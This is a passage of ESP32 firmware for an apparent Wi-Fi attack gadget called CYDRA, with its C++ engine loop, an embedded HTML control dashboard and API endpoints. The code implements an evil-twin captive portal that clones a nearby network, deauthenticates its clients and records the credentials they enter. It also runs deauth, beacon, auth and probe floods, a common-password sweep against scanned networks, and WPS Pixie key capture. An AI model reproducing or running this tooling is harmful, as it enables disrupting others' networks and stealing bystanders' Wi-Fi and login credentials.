                      "<HTML><HEAD><TITLE>Success</TITLE></HEAD><BODY>Success</BODY></HTML>");
          return;
        }
        if (uri == "/ncsi.txt") { portal.send(200, "text/plain", "Microsoft NCSI"); return; }
        if (uri == "/connecttest.txt") { portal.send(200, "text/plain", "Microsoft Connect Test"); return; }
      }
      portalPage(false, "");
    });
  }
  portal.onNotFound([]() {
    noteVisitor();
    portalPage(false, "");
  });
  }
  portal.begin();
}

static void utf8Pop(String &s) {
  int n = s.length();
  if (n <= 0) return;
  int k = n - 1;
  while (k > 0 && (((uint8_t)s[k]) & 0xC0) == 0x80) k--;
  s.remove(k);
}

bool portalStart(int idx, int twin) {
  if (gPortalOn) return true;
  if (idx < 0 || idx >= gScanCount) return false;
  String ssid = gScan[idx].ssid;
  if (ssid == "(hidden)") return false;
  if (twin == 1) {
    while (ssid.length() > 29) utf8Pop(ssid);
    ssid += "\u200B";
  } else if (twin == 2) {
    while (ssid.length() > 26) utf8Pop(ssid);
    ssid += "_Guest";
  }
  // softAP truncates at 32 bytes; keep the suffix intact.

  stopAll();
  if (gWpsState == WPS_RUN) wpsPixieStop();
  WiFi.softAPdisconnect(true);
  delay(80);
  WiFi.mode(WIFI_AP);
  delay(40);
  if (!WiFi.softAP(ssid.c_str(), nullptr, gScan[idx].ch, 0, 8)) return false;

  gPortalSsid = ssid;
  gPortalHits = 0;
  gVisitorCount = 0;
  gPortalDisassoc = true;
  gMode = M_PORTAL;
  dns.start(53, "*", WiFi.softAPIP());
  portalBegin();

  esp_netif_t *apNetif = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
  if (apNetif) {
    esp_netif_ip_info_t ipInfo;
    if (esp_netif_get_ip_info(apNetif, &ipInfo) == ESP_OK) {
      esp_netif_dhcps_stop(apNetif);
      esp_netif_dhcps_option(apNetif, ESP_NETIF_OP_SET,
                             ESP_NETIF_DOMAIN_NAME_SERVER, &ipInfo.ip,
                             sizeof(ipInfo.ip));
      esp_netif_dhcps_start(apNetif);
    }
  }

  wifi_tests::sniffStart(gScan[idx].bssid, gScan[idx].ch);
  gPortalOn = true;
  gMsg = "portal up on " + ssid;
  return true;
}

void portalStop() {
  portal.stop();
  dns.stop();
  wifi_tests::sniffStop();
  gPortalOn = false;
  gPortalSsid = "";
  WiFi.softAPdisconnect(true);
  delay(60);
  WiFi.mode(WIFI_AP);
  String pass = readWebPass();
  WiFi.softAP("CYDRA-CONTROL", pass.c_str(), 6, 0, 8);
  gMode = M_IDLE;
  gMsg = "portal stopped";
}

// --------------------------------------------------------------------------
// engines tick
// --------------------------------------------------------------------------
void tick() {
  if (gStopAt && millis() - gStopAt < 250) return;
  ptStep();

  if (gScanPending) {
    int r = WiFi.scanComplete();
    if (r >= 0) collectScan(r);
    else if (r == WIFI_SCAN_FAILED) gScanPending = false;
  }

  if (gWpsState == WPS_SCAN) {
    if (millis() - gWpsScanT0 > 6000) {
      esp_wifi_set_promiscuous(false);
      esp_wifi_set_promiscuous_rx_cb(nullptr);
      gWpsState = WPS_DONE;
      gMsg = "wps scan done";
    } else if (millis() - gWpsScanT0 > (uint32_t)gWpsScanCh * 420) {
      if (gWpsScanCh < 13) {
        gWpsScanCh++;
        esp_wifi_set_channel(gWpsScanCh, WIFI_SECOND_CHAN_NONE);
      }
    }
  }

  if (gWpsState == WPS_RUN && millis() - gWpsAt > 60000) wpsPixieStop();

  if (gPortalOn) {
    // Only sweep clients of the target AP while our own softAP is empty; once a
    // phone joins the clone, radio silence is what keeps it there.
    if (gPortalDisassoc && WiFi.softAPgetStationNum() == 0 &&
        millis() - gLastDisassoc > 2500) {
      gLastDisassoc = millis();
      wifi_tests::ClientRef clients[16];
      int n = wifi_tests::sniffCopy(clients, 16);
      for (int i = 0; i < n; i++) {
        wifi_tests::sendDeauth(clients[i]);
        gSent++;
      }
    }
    return;
  }

  switch (gMode) {
    case M_DEAUTH_ALL: {
      static uint32_t lastHop = 0, lastHit = 0;
      if (millis() - lastHop > 90) {
        lastHop = millis();
        if (!apBusy()) {
          gHop = (gHop >= 13) ? 1 : gHop + 1;
          esp_wifi_set_channel(gHop, WIFI_SECOND_CHAN_NONE);
        }
      }
      if (millis() - lastHit > 140) {
        lastHit = millis();
        wifi_tests::ClientRef clients[24];
        int n = wifi_tests::sniffCopy(clients, 24);
        for (int i = 0; i < n; i++) {
          wifi_tests::sendDeauth(clients[i]);
          gSent++;
        }
      }
      break;
    }
    case M_DEAUTH_AP: {
      static uint32_t last = 0;
      if (millis() - last > 110) {
        last = millis();
        wifi_tests::ClientRef clients[16];
        int n = wifi_tests::sniffCopy(clients, 16);
        for (int i = 0; i < n; i++) {
          wifi_tests::sendDeauth(clients[i]);
          gSent++;
        }
      }
      break;
    }
    case M_BEACON: {
      static uint32_t last = 0;
      if (millis() - last > 90) {
        last = millis();
        for (int i = 0; i < 6; i++) sendBeacon(kBait[gSeq % kBaitCount], gHop);
      }
      static uint32_t hop = 0;
      if (millis() - hop > 250) {
        hop = millis();
        if (!apBusy()) {
          gHop = (gHop >= 13) ? 1 : gHop + 1;
          esp_wifi_set_channel(gHop, WIFI_SECOND_CHAN_NONE);
        }
      }
      break;
    }
    case M_AUTH: {
      static uint32_t last = 0;
      if (millis() - last > 18) {
        last = millis();
        for (int i = 0; i < 4; i++) {
          sendAuthFrame();
          gSent++;
        }
      }
      break;
    }
    case M_PROBE_LOAD: {
      static uint32_t last = 0, hop = 0;
      if (millis() - last > 12) {
        last = millis();
        for (int i = 0; i < 5; i++) sendProbeLoadFrame();
      }
      if (millis() - hop > 100) {
        hop = millis();
        if (!apBusy()) {
          gHop = (gHop >= 13) ? 1 : gHop + 1;
          esp_wifi_set_channel(gHop, WIFI_SECOND_CHAN_NONE);
        }
      }
      break;
    }
    case M_RECON_PROBE:
    case M_RECON_CHAN:
    case M_RECON_IDS: {
      static uint32_t hop = 0;
      uint32_t step = gMode == M_RECON_PROBE ? 160 : 120;
      if (millis() - hop > step) {
        hop = millis();
        if (!apBusy()) {
          gHop = (gHop >= 13) ? 1 : gHop + 1;
          esp_wifi_set_channel(gHop, WIFI_SECOND_CHAN_NONE);
        }
      }
      break;
    }
    default:
      break;
  }
}

// --------------------------------------------------------------------------
// dashboard page
// --------------------------------------------------------------------------
const char DASH[] PROGMEM = R"HTML(<!doctype html><html><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>CYDRA // CONTROL</title><style>
*{box-sizing:border-box}body{margin:0;background:#0a0d0b;color:#cfe9d4;font:15px/1.4 ui-monospace,Menlo,monospace;padding:12px 12px 40px}
h1{font-size:16px;letter-spacing:1px;margin:0;color:#57ff7d}h1 b{color:#ffb020}
@media(max-width:420px){body{padding:8px 8px 40px}.row{flex-wrap:wrap}.b button{margin:2px 0}}
.sub{color:#6f9a78;font-size:11px;margin:3px 0 12px}
details{background:#0f1512;border:1px solid #1c3524;border-radius:8px;margin:8px 0}
summary{padding:12px;color:#9dffb6;cursor:pointer;font-size:14px;letter-spacing:.5px}
.body{padding:0 12px 12px}
.note{margin:0 0 8px;color:#7ba887;font-size:11px;line-height:1.5}
button{width:100%;padding:12px;margin:4px 0;background:#12231a;color:#9dffb6;border:1px solid #244b31;border-radius:7px;font:inherit}
button.warn{color:#ffc14d;border-color:#5b3f10}button.bad{color:#ff7272;border-color:#5c1c1c}
.row{display:flex;gap:8px;justify-content:space-between;align-items:center;padding:8px 0;border-bottom:1px solid #16281d;font-size:12px}
.row:last-child{border:0}.ss{overflow:hidden;text-overflow:ellipsis;white-space:nowrap;min-width:0}
.m{color:#6f9a78;font-size:11px}.b{display:flex;gap:6px;flex:0 0 auto}
.b button{width:auto;padding:7px 9px;margin:0;font-size:11px}
.v{color:#ffb020}.k{color:#5f8f6b;font-size:10px;letter-spacing:1px}
pre{white-space:pre-wrap;word-break:break-all;font-size:11px;color:#9dffb6;margin:6px 0 0;max-height:160px;overflow:auto}
 body:before{content:'';position:fixed;inset:0;pointer-events:none;z-index:9;background:repeating-linear-gradient(0deg,rgba(87,255,125,.035) 0 1px,transparent 1px 3px);animation:scan 9s linear infinite}
 @keyframes scan{from{background-position:0 0}to{background-position:0 300px}}
 @keyframes glow{0%,100%{text-shadow:0 0 0 rgba(87,255,125,0)}50%{text-shadow:0 0 14px rgba(87,255,125,.5)}}
 h1{animation:glow 3.4s ease-in-out infinite}
 summary:hover{background:#122018;color:#fff}
 button:active{transform:translateY(1px);background:#1b3527}
 canvas{width:100%;height:auto;border:1px solid #1c3524;border-radius:6px;background:#050806;display:block;image-rendering:pixelated}
 .pad{display:grid;grid-template-columns:repeat(3,1fr);gap:6px;margin-top:8px}
 .pad button{margin:0;padding:12px 0;font-size:17px}
</style></head><body>
<h1>CYDRA <b>//</b> CONTROL</h1><div class=sub><span id=link>connecting</span> &middot; <span id=mode>idle</span></div>

<details open><summary>NETWORKS</summary><div class=body>
<p class=note>Scan, then test or clone any network in the list.</p>
<button onclick=scan()>SCAN WI-FI</button>
<div id=nets class=m>not scanned</div></div></details>

<details><summary>ACTIVE TESTS</summary><div class=body>
<p class=note>Deauth all hops every channel and disassoc every client it sees. Beacon test uses bait names. Load tests churn tables and rarely disconnect anyone.</p>
<button class=bad onclick=go('/api/deauth?all=1')>DEAUTH FLOOD</button>
<button class=warn onclick=go('/api/beacon?on=1')>BEACON SPAM</button>
<button onclick=go('/api/auth')>AUTH FLOOD</button>
<button onclick=go('/api/probeload')>PROBE FLOOD</button>
<div class=row><span class=k>FRAMES</span><span class=v id=frames>0</span></div>
<div class=row><span class=k>CHANNEL</span><span class=v id=ch>6</span></div>
</div></details>

<details><summary>RECON</summary><div class=body>
<p class=note>Passive listeners. Probe sniff counts remembered networks, channel map shows traffic per channel, deauth ids counts deauth events around you.</p>
<div class=row><span class=k>PROBES</span><span class=v id=probes>0</span></div>
<div class=row><span class=k>DEAUTH</span><span class=v id=dfr>0</span></div>
<div class=row><span class=k>DISASSOC</span><span class=v id=dsc>0</span></div>
<button onclick=go('/api/recon?m=probe')>PROBE SNIFF</button>
<button onclick=go('/api/recon?m=chan')>CHANNEL MAP</button>
<button onclick=go('/api/recon?m=ids')>DEAUTH IDS</button>
<div id=bars class=m></div></div></details>

<details><summary>EVIL PORTAL</summary><div class=body>
<p class=note>Clones a network from the scan list, disassoc its clients and serves a login page on port 80. The control panel moves with the AP: rejoin the cloned name and open 192.168.4.1:8080.</p>
<div class=row><span class=k>STYLE</span><span>
<select id=twin><option value=0>same name<option value=1>invisible<option value=2>guest suffix</select></span></div>
<div class=row><span class=k>SSID</span><span class=v id=psid>none</span></div>
<button class=warn onclick=portalStart()>START ON SELECTED</button>
<button onclick=go('/api/portal?on=0')>STOP PORTAL</button>
<div class=row><span class=k>RECORDED</span><span class=v id=hits>0</span></div>
<div id=devs class=m></div>
</div></details>

<details><summary>PASS TEST</summary><div class=body>
<p class=note>Runs a short common-key list against the scanned networks, one attempt at a time, and logs any hit. Six and a half seconds per key.</p>
<button onclick=go('/api/passtest?run=1')>START SWEEP</button>
<button onclick=go('/api/passtest?clear=1')>RESET</button>
<div class=row><span class=k>PROGRESS</span><span class=v id=pt>idle</span></div>
<pre id=ptlog></pre></div></details>

<details><summary>WPS</summary><div class=body>
<p class=note>Scans beacons for the WPS information element, then runs an enrollee handshake against the selected AP and shows M1 to M8 plus the keys it catches.</p>
<button onclick=go('/api/wps?scan=1')>SCAN WPS</button>
<div id=wps class=m>not scanned</div>
<div class=row><span class=k>CAPTURE</span><span class=v id=wpsst>off</span></div>
<pre id=wpslog></pre>
<button class=bad onclick=go('/api/wps?stop=1')>STOP CAPTURE</button>
</div></details>

<details><summary>FUN &amp; GAMES</summary><div class=body>
<p class=note>An arcade panel plus effects drawn on the device screen itself. Swipe the canvas to steer, or use the arrow keys.</p>
<canvas id=snk width=300 height=180></canvas>
<div class=pad>
 <span></span><button onclick=dir(3)>&#9650;</button><span></span>
 <button onclick=dir(1)>&#9664;</button><button onclick=snakeStart()>START</button><button onclick=dir(0)>&#9654;</button>
 <span></span><button onclick=dir(2)>&#9660;</button><span></span>
</div>
<div class=row><span class=k>SCORE</span><span class=v id=snks>0</span></div>
<div class=row><span class=k>DEVICE FX</span><span class=v id=fxst>off</span></div>
<button onclick="go('/api/fun?m=globe')">GLOBE</button>
<button onclick="go('/api/fun?m=radar')">RADAR</button>
<button onclick="go('/api/fun?m=color')">COLOUR WASH</button>
<button class=bad onclick="go('/api/fun?m=off')">STOP FX</button>
</div></details>

<details><summary>TOOLS &amp; STORAGE</summary><div class=body>
<p class=note>Reads the SD card slot and writes the capture log to it. A card that will not mount is usually missing or seated badly.</p>
<button onclick=sdList()>READ SD</button>
<button onclick=saveLogs()>SAVE LOGS TO SD</button>
<div id=sdf class=m>not read</div>
</div></details>

<details><summary>SAVED CREDENTIALS</summary><div class=body>
<p class=note>Everything the portal captured, newest last.</p>
<button onclick=savedLogins()>LOAD LOG</button>
<button class=bad onclick="if(confirm('Delete every saved capture and the SD export?'))go('/api/savedLogins?clear=1')">CLEAR LOG</button>
<div id=savedLogins class=m>not loaded</div></div></details>

<details><summary>SYSTEM</summary><div class=body>
<button onclick=go('/api/bright?v=255')>BRIGHT MAX</button>
<button onclick=go('/api/bright?v=40')>BRIGHT LOW</button>
<div class=row><span class=k>HOTSPOT PASSWORD</span><span class=v id=pw>8 chars</span></div>
<button onclick=setPass()>CHANGE PASSWORD</button>
<button class=bad onclick="if(confirm('Restart the ESP now?'))go('/api/reboot')">REBOOT ESP</button>
<p class=note>8-10 printable characters. The hotspot restarts with the new password after REBOOT.</p>
<div class=row><span class=k>FLASH</span><span class=m id=ver>-</span></div>
</div></details>

<button onclick=go('/api/stop')>STOP EVERYTHING</button>
<script>
const $=s=>document.querySelector(s);
const esc=s=>String(s).replace(/[&<>"]/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c]));
let K=localStorage.getItem('cydk')||'';
function askK(){K=prompt('Pair code on the CYD screen (4 digits)')||'';localStorage.setItem('cydk',K);return K;}
if(!K)askK();
function ku(u){return u+(u.indexOf('?')>=0?'&':'?')+'k='+encodeURIComponent(K);}
async function j(u){const r=await fetch(ku(u),{cache:'no-store'});if(r.status===403){if(!askK())return {};return j(u);}return await r.json();}
function go(u,_ok){if(!_ok&&/deauth|beacon|portal|auth|probe|wps|passtest|fun|fx/.test(u)&&!confirm('Start this active test on the radio?'))return;fetch(ku(u),{cache:'no-store'}).then(r=>{if(r.status===403){if(askK())go(u,true);return;}poll();});}
let sel=-1;
async function scan(){$('#nets').textContent='scanning...';sel=-1;$('#psid').textContent='#';await j('/api/scan?start=1');let a=[];for(let i=0;i<8;i++){await new Promise(r=>setTimeout(r,900));a=await j('/api/scan');if(a.length)break;}let h='';a.forEach((n,i)=>{h+=`<div class=row><div class=ss>${esc(n.s)}<div class=m>ch${n.c} ${n.r}dBm ${n.o?'open':'wpa'}</div></div><div class=b><button onclick="pick(${i})">SEL</button><button onclick="go('/api/deauth?i=${i}')">DISASSOC</button></div></div>`});$('#nets').innerHTML=h||'<div class=m>none</div>';}
function pick(i){sel=i;const r=document.querySelectorAll('#nets .row');r.forEach(x=>x.style.background='');if(r[i])r[i].style.background='#16301f';$('#psid').textContent='#'+i;}
function portalStart(){if(sel<0)return alert('tap SEL on a network first');go(`/api/portal?on=1&i=${sel}&t=${$('#twin').value}`);}
async function setPass(){const p=prompt('Hotspot password (8-10 printable characters)');if(p===null)return;const r=await fetch(ku('/api/pass'),{method:'POST',headers:{'Content-Type':'text/plain'},body:p});if(r.status===403){if(askK())return setPass();return;}const a=await r.json();if(!a.ok)alert(a.err||'password rejected');}
function bars(n){let h='';for(let i=0;i<13;i++){const v=n&&n[i]?n[i]:0;h+=`<span style="display:inline-block;width:6px;margin-right:2px;background:${v>12?'#57ff7d':'#1f4a2b'};height:${Math.max(4,Math.min(40,4+v*3))}px;vertical-align:bottom"></span>`}$('#bars').innerHTML=h;}
async function poll(){try{const s=await j('/api/status');$('#link').textContent='online';$('#mode').textContent=s.msg;$('#frames').textContent=s.sent;$('#ch').textContent=s.ch;$('#probes').textContent=s.probes;$('#dfr').textContent=s.deauth;$('#dsc').textContent=s.disassoc;bars(s.chan);
$('#hits').textContent=s.hits;$('#psid').textContent=s.portal||$('#psid').textContent;$('#devs').innerHTML=(s.dev||[]).map(d=>`<div class=row><span>${esc(d.ip)}</span><span class=m>${esc(d.os)}</span></div>`).join('');
$('#pt').textContent=s.pt;$('#ptlog').textContent=s.ptlog||'';$('#wpsst').textContent=s.wps;$('#wpslog').textContent=s.wpslog||'';
$('#pw').textContent=s.pwlen+' chars';$('#fxst').textContent=['off','globe','radar','colour'][s.fx||0];$('#ver').textContent='v'+(s.ver||'?');
}catch(e){$('#link').textContent='offline'}}
async function savedLogins(){const c=await j('/api/savedLogins');$('#savedLogins').innerHTML=c.length?c.map(x=>`<div class=row><div class=ss>${esc(x)}</div></div>`).join(''):'<div class=m>none</div>';}
function wpsList(a){$('#wps').innerHTML=a.length?a.map((w,i)=>`<div class=row><div class=ss>${esc(w.s)}<div class=m>ch${w.c} ${w.r}dBm flags ${w.f}</div></div><div class=b><button onclick="go('/api/wps?start=${i}')">PIXIE</button></div></div>`).join(''):'<div class=m>no wps ap found</div>';}
const _scan=window.scan;window.scan=async function(){await _scan();const a=await j('/api/wps?list=1');wpsList(a);};
const cv=$('#snk'),cg=cv.getContext('2d');let snk=null,sdir=0,sfood=[10,6],stimer=null,sscore=0;
function snakeDraw(){cg.fillStyle='#050806';cg.fillRect(0,0,300,180);if(!snk){cg.fillStyle='#57ff7d';cg.font='14px monospace';cg.fillText('press START',100,94);return;}
 snk.forEach((p,i)=>{cg.fillStyle=i?'#3ddc6a':'#9dffb6';cg.fillRect(p[0]*15+1,p[1]*15+1,13,13)});
 cg.fillStyle='#ffb020';cg.fillRect(sfood[0]*15+2,sfood[1]*15+2,11,11);}
function dir(d){if(!snk)return;if(d===0&&sdir===1)return;if(d===1&&sdir===0)return;if(d===2&&sdir===3)return;if(d===3&&sdir===2)return;sdir=d;}
function freeFood(){let x,y,ok=false;for(let k=0;k<200&&!ok;k++){x=Math.floor(Math.random()*20);y=Math.floor(Math.random()*12);ok=!snk.some(p=>p[0]===x&&p[1]===y);}sfood=[x,y];}
function snakeStart(){clearInterval(stimer);snk=[[6,6],[5,6],[4,6]];sdir=0;sscore=0;$('#snks').textContent=0;freeFood();snakeDraw();
 stimer=setInterval(()=>{if(!snk)return;const d=[[1,0],[-1,0],[0,1],[0,-1]][sdir];const h=[snk[0][0]+d[0],snk[0][1]+d[1]];const willEat=h[0]===sfood[0]&&h[1]===sfood[1];
  const body=willEat?snk:snk.slice(0,-1);
  if(h[0]<0||h[0]>19||h[1]<0||h[1]>11||body.some(p=>p[0]===h[0]&&p[1]===h[1])){clearInterval(stimer);stimer=null;snk=null;cg.fillStyle='#050806';cg.fillRect(0,0,300,180);cg.fillStyle='#ff7272';cg.font='16px monospace';cg.fillText('GAME OVER '+sscore,84,94);return;}
  snk.unshift(h);if(willEat){sscore+=10;$('#snks').textContent=sscore;freeFood();}else snk.pop();snakeDraw();},110);}
snakeDraw();
let stx=0,sty=0;
cv.addEventListener('touchstart',e=>{stx=e.touches[0].clientX;sty=e.touches[0].clientY},{passive:true});
cv.addEventListener('touchend',e=>{const dx=e.changedTouches[0].clientX-stx,dy=e.changedTouches[0].clientY-sty;if(Math.max(Math.abs(dx),Math.abs(dy))<18)return;if(Math.abs(dx)>Math.abs(dy))dir(dx>0?0:1);else dir(dy>0?2:3)},{passive:true});
document.addEventListener('keydown',e=>{if(!cv.offsetParent)return;if(e.key==='ArrowRight')dir(0);if(e.key==='ArrowLeft')dir(1);if(e.key==='ArrowDown')dir(2);if(e.key==='ArrowUp')dir(3);});
async function sdList(){const a=await j('/api/sd');if(!a.ok){$('#sdf').innerHTML='<div class=m>no card mounted</div>';return;}
 $('#sdf').innerHTML=`<div class=row><span class=k>CARD</span><span class=v>${(a.free/1048576).toFixed(1)} MB free of ${(a.total/1048576).toFixed(1)} MB</span></div>`+((a.files&&a.files.length)?a.files.map(f=>`<div class=row><div class=ss>${esc(f.n)}</div><span class=m>${f.d?'dir':(f.s>1024?Math.round(f.s/1024)+' KB':f.s+' B')}</span></div>`).join('')+(a.more?'<div class=m>first 100 shown - more on card</div>':''):'<div class=m>empty</div>');}
async function saveLogs(){const a=await j('/api/save');$('#sdf').innerHTML=a.ok?'<div class=row><span class=k>SAVED</span><span class=v>/cyd-log.txt</span></div>':'<div class=m>no card mounted</div>';}
setInterval(poll,1200);poll();(async()=>{const a=await j('/api/wps?list=1');wpsList(a)})();
</script></body></html>)HTML";

// --------------------------------------------------------------------------
// dashboard endpoints
// --------------------------------------------------------------------------
// The AP being up is not authorisation: anyone in radio range can reach the
// dashboard, so control and private data need the code shown on the panel.
bool pairOk() {
  static uint8_t fails = 0;
  static uint32_t lockedUntil = 0;
  if (gPairCode.length() == 0) return false;
  if (millis() < lockedUntil) return false;
  String k = server.arg("k");
  if (k.length() == 0) k = server.header("X-Pair");
  if (k.length() && k == gPairCode) {
    fails = 0;
    return true;
  }
  if (k.length()) {
    // Slow down guessing: a 4-digit code is only 9000 values.
    if (++fails >= 8) {
      fails = 0;
      lockedUntil = millis() + 30000;
    }
  }
  return false;
}

void beginApi() {
  // WebServer::on() appends handlers and stop() never clears them; a second
  // beginApi() would double-register every route.
  static bool apiBegun = false;
  if (apiBegun) return;
  apiBegun = true;
  server.on("/", HTTP_GET, []() {
    server.sendHeader("Cache-Control", "no-store");
    server.send_P(200, "text/html", DASH);
  });

  server.on("/api/pair", HTTP_GET, []() {
    bool ok = pairOk();
    server.send(ok ? 200 : 403, "application/json",
                ok ? "{\"ok\":true}" : "{\"ok\":false}");
  });

  server.on("/api/status", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    String j = "{";
    const char *mode = gPortalOn ? "portal"
                       : gMode == M_DEAUTH_ALL ? "deauth-all"
                       : gMode == M_DEAUTH_AP ? "deauth-ap"
                       : gMode == M_BEACON ? "beacon"
                       : gMode == M_AUTH ? "auth-load"
                       : gMode == M_PROBE_LOAD ? "probe-load"
                       : gMode == M_RECON_PROBE ? "probe-sniff"
                       : gMode == M_RECON_CHAN ? "channel-map"
                       : gMode == M_RECON_IDS ? "deauth-ids" : "idle";
    j += "\"mode\":\"" + String(mode) + "\",";
    j += "\"msg\":\"" + jsonEscape(gMsg) + "\",";
    j += "\"sent\":" + String(gSent) + ",";
    j += "\"ch\":" + String(gHop) + ",";
    j += "\"probes\":" + String(gProbes) + ",";
    j += "\"deauth\":" + String(gDeauthFrames) + ",";
    j += "\"disassoc\":" + String(gDisassocFrames) + ",";
    j += "\"chan\":[";
    for (int i = 1; i <= 13; i++) {
      if (i > 1) j += ",";
      j += String(gChFrames[i]);
    }
    j += "],";
    j += "\"portal\":\"" + jsonEscape(gPortalSsid) + "\",";
    j += "\"hits\":" + String(gPortalHits) + ",";
    j += "\"dev\":[";
    static const char *osName[] = {"?", "android", "ios", "windows", "mac",
                                   "linux"};
    for (int i = 0; i < gVisitorCount; i++) {
      if (i) j += ",";
      char ip[20];
      snprintf(ip, sizeof(ip), "%u.%u.%u.%u", (unsigned)gVisitors[i].ip & 0xFF,
               (unsigned)(gVisitors[i].ip >> 8) & 0xFF,
               (unsigned)(gVisitors[i].ip >> 16) & 0xFF,
               (unsigned)(gVisitors[i].ip >> 24) & 0xFF);
      j += "{\"ip\":\"" + String(ip) + "\",\"os\":\"" +
           String(osName[gVisitors[i].os < 6 ? gVisitors[i].os : 0]) + "\"}";
    }
    j += "],";
    j += "\"pt\":\"" + String(gPt == PT_RUN ? "running" : gPt == PT_DONE ? "done" : "idle") +
         " " + String(gPtTried) + "/" + String(gPtOk) + "\",";
    j += "\"ptlog\":\"" + jsonEscape(gPtLog) + "\",";
    j += "\"wps\":\"" + String(gWpsState == WPS_SCAN ? "scanning" : gWpsState == WPS_RUN ? "capturing" : gWpsState == WPS_DONE ? "done " + String(gWpsCount) : "off") + "\",";
    j += "\"wpslog\":\"" + jsonEscape(String("M:") + String(gWpsMsg, BIN) + "\n" + "PKE:" + String(gPkeHex).substring(0, 64) + "\nPKR:" + String(gPkrHex).substring(0, 64) + "\nEN:" + String(gEnHex) + "\nRN:" + String(gRnHex)) + "\",";
    j += "\"pwlen\":" + String(readWebPass().length());
    j += ",\"ver\":\"" CYDRA_VERSION "\"";
    j += ",\"fx\":" + String(gFx);
    j += "}";
    server.send(200, "application/json", j);
  });

  server.on("/api/scan", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (server.hasArg("start")) {
      if (gMode != M_IDLE) stopAll();
      if (!gScanPending) {
        WiFi.scanDelete();
        WiFi.scanNetworks(true, true);
        gScanPending = true;
      }
    }
    String j = "[";
    for (int i = 0; i < gScanCount; i++) {
      if (i) j += ",";
      j += "{\"s\":\"" + jsonEscape(String(gScan[i].ssid)) + "\",";
      j += "\"c\":" + String(gScan[i].ch) + ",";
      j += "\"r\":" + String(gScan[i].rssi) + ",";
      j += "\"o\":" + String(gScan[i].open ? "true" : "false") + "}";
    }
    j += "]";
    server.send(200, "application/json", j);
  });

  server.on("/api/deauth", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (server.hasArg("all")) {
      gMode = M_DEAUTH_ALL;
      gTargetSsid[0] = 0;
      wifi_tests::sniffStart(nullptr, 6);
      gMsg = "deauth all, hopping 1-13";
      gStarted = millis();
    } else if (server.hasArg("i")) {
      int i = server.arg("i").toInt();
      if (i >= 0 && i < gScanCount) {
        memcpy(gTarget, gScan[i].bssid, 6);
        gTargetCh = gScan[i].ch;
        snprintf(gTargetSsid, sizeof(gTargetSsid), "%s", gScan[i].ssid);
        wifi_tests::sniffStart(gTarget, gTargetCh);
        esp_wifi_set_channel(gTargetCh, WIFI_SECOND_CHAN_NONE);
        gMode = M_DEAUTH_AP;
        gMsg = String("deauth ") + gTargetSsid;
      }
    }
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/beacon", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    bool on = server.arg("on") == "1";
    if (on) {
      stopAll();
      WiFi.mode(WIFI_AP);
      gMode = M_BEACON;
      gHop = 1;
      gMsg = "beacon test";
    } else {
      stopAll();
      gMsg = "stopped";
    }
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/auth", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    stopAll();
    WiFi.mode(WIFI_AP);
    gMode = M_AUTH;
    gMsg = "auth load";
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/probeload", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    stopAll();
    WiFi.mode(WIFI_AP);
    gMode = M_PROBE_LOAD;
    gMsg = "probe load";
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/recon", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    String m = server.arg("m");
    if (m == "probe") reconStart(M_RECON_PROBE);
    else if (m == "chan") reconStart(M_RECON_CHAN);
    else if (m == "ids") reconStart(M_RECON_IDS);
    else stopAll();
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/stop", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (gPortalOn) portalStop();
    stopAll();
    gMsg = "stopped";
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/portal", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    bool on = server.arg("on") == "1";
    bool ok = true;
    if (on) {
      int i = server.arg("i").toInt();
      int twin = server.arg("t").toInt();
      ok = portalStart(i, twin);
    } else {
      portalStop();
    }
    server.send(200, "application/json", ok ? "{\"ok\":true}" : "{\"ok\":false}");
  });

  server.on("/api/passtest", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (server.arg("clear") == "1") ptReset();
    else ptStart();
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/wps", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (server.hasArg("scan")) {
      wpsScanBegin();
      server.send(200, "application/json", "{\"ok\":true}");
    } else if (server.hasArg("start")) {
      wpsPixieStart(server.arg("start").toInt());
      server.send(200, "application/json", "{\"ok\":true}");
    } else if (server.hasArg("stop")) {
      wpsPixieStop();
      server.send(200, "application/json", "{\"ok\":true}");
    } else {
      String j = "[";
      for (int i = 0; i < gWpsCount; i++) {
        if (i) j += ",";
        j += "{\"s\":\"" + jsonEscape(String(gWps[i].ssid)) + "\",\"c\":" +
             String(gWps[i].ch) + ",\"r\":" + String(gWps[i].rssi) + ",\"f\":" +
             String(gWps[i].flags) + "}";
      }
      j += "]";
      server.send(200, "application/json", j);
    }
  });

  server.on("/api/savedLogins", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (server.arg("clear") == "1") {
      Preferences p;
      bool cleared = false;
      if (p.begin("cydsavedLogins", false)) {
        cleared = p.remove("log");
        p.end();
      }
      gVisitorCount = 0;
      gPortalHits = 0;
      wifi_tests::railClear();
      if (sdMount()) SD.remove("/cyd-log.txt");
      server.send(200, "application/json",
                  cleared ? "{\"ok\":true,\"cleared\":true}"
                          : "{\"ok\":true,\"cleared\":false}");
      return;
    }
    String j = "[";
